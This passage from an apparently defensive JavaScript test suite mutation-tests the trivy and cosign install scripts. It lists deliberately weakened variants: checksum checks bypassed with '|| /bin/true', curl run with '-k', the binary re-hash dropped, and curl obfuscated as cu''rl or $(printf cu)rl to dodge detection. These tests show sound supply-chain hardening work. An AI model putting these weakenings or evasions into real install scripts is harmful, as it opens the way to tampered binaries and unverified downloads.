  ['trivy: `|| /bin/true` on the listing check', 'trivy', sub('[ "$listed" = "$got_tar" ] || fail "${TARBALL} digest is not listed in the verified ${CHECKSUMS}"', '[ "$listed" = "$got_tar" ] || /bin/true')],
  ['trivy: set "+e"', 'trivy', sub('# 4. extract', 'set "+e"\n# 4. extract')],
  ['trivy: function shadowing tar', 'trivy', sub('set -euo pipefail\n', 'set -euo pipefail\ntar() { command tar "$@"; }\n')],
  // m-2: curl hardening
  ['trivy: curl -sk', 'trivy', sub('curl -q ', 'curl -q -sk ')],
  ['trivy: curl -fsSLk', 'trivy', sub('curl -q --fail --silent --show-error --location', 'curl -q -fsSLk')],
  ['trivy: curl without -q', 'trivy', sub('curl -q ', 'curl ')],
  ['trivy: curl without --max-time', 'trivy', sub(' --max-time 300', '')],
  ['trivy: curl without --retry', 'trivy', sub(' --retry 3 --retry-all-errors', '')],
  ['cosign: curl -sk', 'cosign', sub('curl -q ', 'curl -q -sk ')],
  ['cosign: curl without -q', 'cosign', sub('curl -q ', 'curl ')],
  ['cosign: curl without --connect-timeout', 'cosign', sub(' --connect-timeout 20', '')],
  // m-3: wrong bytes installed
  ['trivy: tarball installed as trivy', 'trivy', sub('install -m 0755 "$work/x/trivy" "$dest/trivy"', 'install -m 0755 "$work/$TARBALL" "$dest/trivy"')],
  ['cosign: wrong file installed as cosign', 'cosign', sub('install -m 0755 "$work/$ASSET" "$dest/cosign"', 'printf x > "$work/y" && install -m 0755 "$work/y" "$dest/cosign"')],
  // m-5: default digest path, CDPATH
  ['trivy: default digest path moved', 'trivy', sub('$here/../ci/tools.sha256', '$here/../ci/other.sha256')],
  ['cosign: default digest path moved', 'cosign', sub('$here/../ci/tools.sha256', '$here/../ci/other.sha256')],
  ['trivy: CDPATH-unsafe cd', 'trivy', sub("CDPATH='' cd -- ", 'cd ')],
  ['cosign: CDPATH-unsafe cd', 'cosign', sub("CDPATH='' cd -- ", 'cd ')],
  // review follow-up: private cosign copy, split command words
  ['trivy: runs $dest/cosign instead of the copy', 'trivy', sub('"$cosign_run" verify-blob', '"$cosign" verify-blob')],
  ['trivy: copy not hashed (hash of the original)', 'trivy', sub('[ "$(sha256_of "$cosign_run")" = "$want_cosign" ]', '[ "$(sha256_of "$cosign")" = "$want_cosign" ]')],
  ["trivy: cu''rl", 'trivy', sub('curl -q ', "cu''rl -q ")],
  ['trivy: c\\url', 'trivy', sub('curl -q ', 'c\\url -q ')],
  ['trivy: $(printf cu)rl', 'trivy', sub('curl -q ', '$(printf cu)rl -q ')],
  ["cosign: cu''rl", 'cosign', sub('curl -q ', "cu''rl -q ")],
  ['cosign: c\\url', 'cosign', sub('curl -q ', 'c\\url -q ')],
  ['cosign: $(printf cu)rl', 'cosign', sub('curl -q ', '$(printf cu)rl -q ')],
  // m-10: the cosign binary is re-hashed
  ['trivy: cosign re-hash dropped', 'trivy', sub('{ [ -f "$cosign" ] && install -m 0700 "$cosign" "$cosign_run" && [ "$(sha256_of "$cosign_run")" = "$want_cosign" ]; } || fail "${cosign} is not the pinned cosign (sha256 differs from ${COSIGN_ASSET} in ${digests})"', ':')],
  ['trivy: cosign re-hash only -x', 'trivy', sub('{ [ -f "$cosign" ] && install -m 0700 "$cosign" "$cosign_run" && [ "$(sha256_of "$cosign_run")" = "$want_cosign" ]; } ||', '[ -x "$cosign" ] ||')],
];

for (const [label, kind, mutate] of MUTANTS) {
  test(`mutant caught: ${label}`, () => {
    const base = kind === 'trivy' ? TRIVY_SRC : COSIGN_SRC;
    const mutated = mutate(base);
    assert.notEqual(mutated, base);
    assert.ok(defects(kind, mutated).length > 0, 'mutant went undetected');
  });
}

test('digest-file mutants are caught: changed digest, missing line, short digest', () => {
  for (const mut of [
    TOOLS.replace(PINNED[TARBALL], `0${PINNED[TARBALL].slice(1)}`),
    TOOLS.split('\n').slice(1).join('\n'),
    TOOLS.replace(PINNED[COSIGN_ASSET], PINNED[COSIGN_ASSET].slice(1)),
  ]) {
    assert.notEqual(mut, TOOLS);
    assert.throws(() => {
      const lines = mut.split('\n').filter((l) => l !== '');
      assert.equal(lines.length, 3);
      for (const l of lines) assert.match(l, /^[0-9a-f]{64} {2}\S+$/);
      assert.deepEqual(Object.fromEntries(lines.map((l) => l.split('  ').reverse())), PINNED);
    });
  }
});

test('TC-E2E-01: changed tarball digest exits non-zero after the download, before extraction, no trivy installed', { skip: process.env.INGUARD_TEST_NETWORK === '1' ? false : 'opt-in real-network test: set INGUARD_TEST_NETWORK=1 (Task 002-27b scan job sets it)', timeout: 240000 }, () => {
  const root = tmp('inguard-e2e-');
  try {
    const dest = path.join(root, 'dest');
    fs.mkdirSync(dest);
    fs.writeFileSync(path.join(dest, 'cosign'), '#!/bin/sh\nexit 1\n', { mode: 0o755 });
    const changed = `${PINNED[TARBALL][0] === '0' ? '1' : '0'}${PINNED[TARBALL].slice(1)}`;
    const digests = path.join(root, 'tools.sha256');
    fs.writeFileSync(digests, TOOLS.replace(PINNED[TARBALL], changed));
    const r = spawnSync('bash', [path.join(REPO, 'scripts/install-trivy.sh'), dest], {
      encoding: 'utf8',
      env: { ...process.env, INGUARD_TOOLS_SHA256: digests },
      timeout: 200000,
    });
    assert.notEqual(r.status, 0);
    assert.match(r.stderr, /sha256 mismatch for trivy_0\.76\.2_Linux-64bit\.tar\.gz: got bc0fc726e017/, r.stderr);
    assert.ok(!fs.existsSync(path.join(dest, 'trivy')));
    assert.deepEqual(fs.readdirSync(dest), ['cosign']);
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});
